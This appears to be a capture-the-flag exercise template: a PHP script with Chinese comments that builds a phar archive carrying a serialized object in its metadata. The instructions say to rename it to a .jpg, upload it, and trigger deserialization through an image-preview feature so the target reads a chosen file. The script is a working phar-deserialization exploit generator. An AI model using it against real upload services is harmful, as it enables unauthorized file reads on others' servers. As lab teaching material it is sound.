<?php
/**
 * B4 · 生成 Phar 包（模板，需自己补完）
 *
 * 用法：
 *     php -d phar.readonly=0 gen_phar.php
 *     生成 poc.phar → 改名成 poc.jpg → 在靶机上传 → 点「预览」触发
 *
 * 要点：
 *   1. 预览功能用 getimagesize() 处理 phar:// 流，元数据里的对象会被反序列化
 *   2. Phar 只认 .phar / .tar / .zip 扩展名才能在生成阶段成包，上传时改名即可
 *   3. 生成必须带 -d phar.readonly=0，否则报 "phar is readonly"
 *
 * TODO：
 *   · 类名、属性名要和题目源码里那个类对齐
 *   · 属性值改成你希望它去读的路径（flag 在站点外）
 */

$out = __DIR__ . '/poc.phar';

// 生成的包和当前脚本同目录；要重新生成，先把旧的删掉
if (file_exists($out)) {
    unlink($out);
}

// ---- TODO: 按题目源码里的类名 / 属性名改这里 ----
class Payload
{
    public $src   = '';          // 析构时会用它去 file_get_contents
    public $label = 'thumbnail';
}
// ------------------------------------------------

try {
    $p = new Phar($out);
    $p->startBuffering();
    $p->addFromString('a.txt', 'placeholder');       // 包里随便放个文件，让包合法
    $p->setStub("<?php __HALT_COMPILER(); ?>");
    $p->setMetadata(new Payload());                  // 关键：元数据里塞序列化对象
    $p->stopBuffering();
} catch (Exception $e) {
    exit("生成失败：" . $e->getMessage() . "\n是否忘了 -d phar.readonly=0 ？\n");
}

echo "已生成：{$out}\n";
echo "下一步：改名成 poc.jpg 上传，然后点预览。\n";
